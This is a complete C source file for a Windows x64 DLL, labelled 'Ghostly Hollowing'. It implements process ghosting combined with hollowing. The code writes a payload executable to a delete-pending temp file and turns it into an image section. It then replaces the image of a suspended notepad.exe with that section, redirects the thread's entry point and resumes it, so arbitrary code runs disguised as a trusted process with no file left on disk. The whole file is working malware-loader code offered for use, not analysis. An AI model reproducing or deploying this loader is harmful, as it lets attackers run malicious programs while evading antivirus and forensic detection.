/*
 * Ghostly Hollowing — native PE-from-memory loader (x64).
 * Technique: delete-pending file → NtCreateSection(SEC_IMAGE) → unmap host →
 * NtMapViewOfSection → PEB.ImageBase + Rip → ResumeThread.
 */
#define WIN32_LEAN_AND_MEAN
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#define MEMEXEC_EXPORTS
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <wchar.h>
#include "memexec.h"

#ifndef NT_SUCCESS
typedef LONG NTSTATUS;
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

#ifndef NTAPI
#define NTAPI __stdcall
#endif

typedef struct _IO_STATUS_BLOCK_LOCAL {
    union {
        NTSTATUS Status;
        PVOID Pointer;
    };
    ULONG_PTR Information;
} IO_STATUS_BLOCK_LOCAL;

#ifndef SECTION_ALL_ACCESS
#define SECTION_ALL_ACCESS 0x000F001F
#endif

#define SEC_IMAGE                 0x1000000
#define ViewShare                 1
#define FileDispositionInformation 13
#define STATUS_IMAGE_NOT_AT_BASE  ((NTSTATUS)0x40000003L)

typedef struct _FILE_DISPOSITION_INFORMATION_EX {
    BOOLEAN DeleteFile;
} FILE_DISPOSITION_INFORMATION_LOCAL;

typedef NTSTATUS (NTAPI *NtSetInformationFile_t)(
    HANDLE, IO_STATUS_BLOCK_LOCAL *, PVOID, ULONG, ULONG);
typedef NTSTATUS (NTAPI *NtCreateSection_t)(
    PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
typedef NTSTATUS (NTAPI *NtMapViewOfSection_t)(
    HANDLE, HANDLE, PVOID *, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
typedef NTSTATUS (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
typedef NTSTATUS (NTAPI *NtClose_t)(HANDLE);

static NtSetInformationFile_t pNtSetInformationFile;
static NtCreateSection_t pNtCreateSection;
static NtMapViewOfSection_t pNtMapViewOfSection;
static NtUnmapViewOfSection_t pNtUnmapViewOfSection;
static NtClose_t pNtClose;

static void set_err(char *err, size_t err_len, const char *msg) {
    if (!err || err_len == 0) return;
    snprintf(err, err_len, "%s", msg ? msg : "error");
}

static int resolve_ntdll(char *err, size_t err_len) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        set_err(err, err_len, "ntdll not loaded");
        return -1;
    }
    pNtSetInformationFile = (NtSetInformationFile_t)GetProcAddress(ntdll, "NtSetInformationFile");
    pNtCreateSection = (NtCreateSection_t)GetProcAddress(ntdll, "NtCreateSection");
    pNtMapViewOfSection = (NtMapViewOfSection_t)GetProcAddress(ntdll, "NtMapViewOfSection");
    pNtUnmapViewOfSection = (NtUnmapViewOfSection_t)GetProcAddress(ntdll, "NtUnmapViewOfSection");
    pNtClose = (NtClose_t)GetProcAddress(ntdll, "NtClose");
    if (!pNtSetInformationFile || !pNtCreateSection || !pNtMapViewOfSection
            || !pNtUnmapViewOfSection || !pNtClose) {
        set_err(err, err_len, "failed to resolve ntdll exports");
        return -1;
    }
    return 0;
}

static int pe_is_amd64(const uint8_t *pe, size_t pe_len, DWORD *out_ep_rva, WORD *out_subsystem) {
    if (pe_len < 0x200) return 0;
    if (pe[0] != 'M' || pe[1] != 'Z') return 0;
    DWORD pe_off = *(DWORD *)(pe + 0x3C);
    if (pe_off + 0x58 >= pe_len) return 0;
    if (*(DWORD *)(pe + pe_off) != 0x00004550) return 0;
    WORD machine = *(WORD *)(pe + pe_off + 4);
    if (machine != 0x8664) return 0;
    WORD magic = *(WORD *)(pe + pe_off + 24);
    if (magic != 0x20B) return 0; /* PE32+ */
    if (out_ep_rva) *out_ep_rva = *(DWORD *)(pe + pe_off + 24 + 16);
    if (out_subsystem) *out_subsystem = *(WORD *)(pe + pe_off + 24 + 68);
    return 1;
}

static HANDLE create_ghost_section(const uint8_t *pe, size_t pe_len, char *err, size_t err_len) {
    wchar_t temp_path[MAX_PATH];
    wchar_t temp_file[MAX_PATH];
    if (GetTempPathW(MAX_PATH, temp_path) == 0
            || GetTempFileNameW(temp_path, L"gh", 0, temp_file) == 0) {
        set_err(err, err_len, "GetTempFileName failed");
        return NULL;
    }

    HANDLE hFile = CreateFileW(
        temp_file,
        GENERIC_READ | GENERIC_WRITE | DELETE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL | FILE_ATTRIBUTE_TEMPORARY,
        NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        set_err(err, err_len, "CreateFile failed");
        DeleteFileW(temp_file);
        return NULL;
    }

    FILE_DISPOSITION_INFORMATION_LOCAL disp;
    memset(&disp, 0, sizeof(disp));
    disp.DeleteFile = TRUE;
    IO_STATUS_BLOCK_LOCAL iosb;
    memset(&iosb, 0, sizeof(iosb));
    NTSTATUS st = pNtSetInformationFile(
        hFile, &iosb, &disp, sizeof(disp), FileDispositionInformation);
    if (!NT_SUCCESS(st)) {
        snprintf(err, err_len, "delete-pending failed 0x%08lx", (unsigned long)st);
        CloseHandle(hFile);
        DeleteFileW(temp_file);
        return NULL;
    }

    DWORD written = 0;
    if (!WriteFile(hFile, pe, (DWORD)pe_len, &written, NULL) || written != pe_len) {
        set_err(err, err_len, "WriteFile failed");
        CloseHandle(hFile);
        DeleteFileW(temp_file);
        return NULL;
    }

    HANDLE hSection = NULL;
    st = pNtCreateSection(
        &hSection,
        SECTION_ALL_ACCESS,
        NULL,
        NULL,
        PAGE_READONLY,
        SEC_IMAGE,
        hFile);
    CloseHandle(hFile); /* completes delete — PE lives in section only */
    DeleteFileW(temp_file);

    if (!NT_SUCCESS(st) || !hSection) {
        snprintf(err, err_len, "NtCreateSection(SEC_IMAGE) failed 0x%08lx", (unsigned long)st);
        return NULL;
    }
    return hSection;
}

MEMEXEC_API int memexec_run_pe(
    const uint8_t *pe,
    size_t pe_len,
    const char *name,
    uint32_t *out_pid,
    char *err,
    size_t err_len)
{
    (void)name;
    if (out_pid) *out_pid = 0;
    if (!pe || pe_len == 0) {
        set_err(err, err_len, "empty payload");
        return 1;
    }
    if (resolve_ntdll(err, err_len) != 0) return 2;

    DWORD ep_rva = 0;
    WORD subsystem = 0;
    if (!pe_is_amd64(pe, pe_len, &ep_rva, &subsystem)) {
        set_err(err, err_len, "only x64 PE32+ EXE supported");
        return 3;
    }
    if (ep_rva == 0) {
        set_err(err, err_len, "zero entry point");
        return 3;
    }

    HANDLE hSection = create_ghost_section(pe, pe_len, err, err_len);
    if (!hSection) return 4;

    wchar_t host[MAX_PATH];
    if (!GetSystemDirectoryW(host, MAX_PATH)) {
        set_err(err, err_len, "GetSystemDirectory failed");
        pNtClose(hSection);
        return 5;
    }
    wcsncat(host, L"\\notepad.exe", MAX_PATH - wcslen(host) - 1);

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    DWORD flags = CREATE_SUSPENDED;
    if (subsystem != 2) { /* not IMAGE_SUBSYSTEM_WINDOWS_GUI */
        flags |= CREATE_NEW_CONSOLE;
    }

    wchar_t cmd[MAX_PATH];
    wcsncpy(cmd, host, MAX_PATH - 1);
    cmd[MAX_PATH - 1] = 0;

    if (!CreateProcessW(host, cmd, NULL, NULL, FALSE, flags, NULL, NULL, &si, &pi)) {
        snprintf(err, err_len, "CreateProcess host failed %lu", GetLastError());
        pNtClose(hSection);
        return 5;
    }

    CONTEXT ctx;
    memset(&ctx, 0, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        snprintf(err, err_len, "GetThreadContext failed %lu", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        pNtClose(hSection);
        return 6;
    }

    /* x64: Rdx = PEB */
    ULONG_PTR peb = (ULONG_PTR)ctx.Rdx;
    if (peb == 0) {
        set_err(err, err_len, "PEB is 0");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        pNtClose(hSection);
        return 6;
    }

    ULONG_PTR host_base = 0;
    SIZE_T got = 0;
    if (!ReadProcessMemory(pi.hProcess, (LPCVOID)(peb + 0x10), &host_base, sizeof(host_base), &got)
            || got != sizeof(host_base)) {
        set_err(err, err_len, "ReadProcessMemory PEB.ImageBase failed");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        pNtClose(hSection);
        return 6;
    }

    pNtUnmapViewOfSection(pi.hProcess, (PVOID)host_base);

    PVOID remote_base = NULL;
    SIZE_T view_size = 0;
    NTSTATUS st = pNtMapViewOfSection(
        hSection,
        pi.hProcess,
        &remote_base,
        0,
        0,
        NULL,
        &view_size,
        ViewShare,
        0,
        PAGE_READONLY);
    pNtClose(hSection);
    hSection = NULL;

    if (!NT_SUCCESS(st) && st != STATUS_IMAGE_NOT_AT_BASE) {
        snprintf(err, err_len, "NtMapViewOfSection failed 0x%08lx", (unsigned long)st);
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 7;
    }
    if (!remote_base) {
        set_err(err, err_len, "mapped base is NULL");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 7;
    }

    ULONG_PTR image_base = (ULONG_PTR)remote_base;
    if (!WriteProcessMemory(pi.hProcess, (LPVOID)(peb + 0x10), &image_base, sizeof(image_base), &got)) {
        set_err(err, err_len, "WriteProcessMemory PEB.ImageBase failed");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 8;
    }

    ctx.Rip = image_base + ep_rva;
    if (!SetThreadContext(pi.hThread, &ctx)) {
        snprintf(err, err_len, "SetThreadContext failed %lu", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 8;
    }

    if (ResumeThread(pi.hThread) == (DWORD)-1) {
        snprintf(err, err_len, "ResumeThread failed %lu", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 9;
    }

    /* brief liveness check */
    DWORD wait = WaitForSingleObject(pi.hProcess, 600);
    DWORD pid = GetProcessId(pi.hProcess);
    if (wait != WAIT_TIMEOUT) {
        DWORD code = 0;
        GetExitCodeProcess(pi.hProcess, &code);
        snprintf(err, err_len, "process died immediately exit=%lu pid=%lu", code, pid);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 10;
    }

    if (out_pid) *out_pid = (uint32_t)pid;
    if (err && err_len) {
        snprintf(err, err_len, "ghosted in-memory pid=%lu base=0x%llx",
                 pid, (unsigned long long)image_base);
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
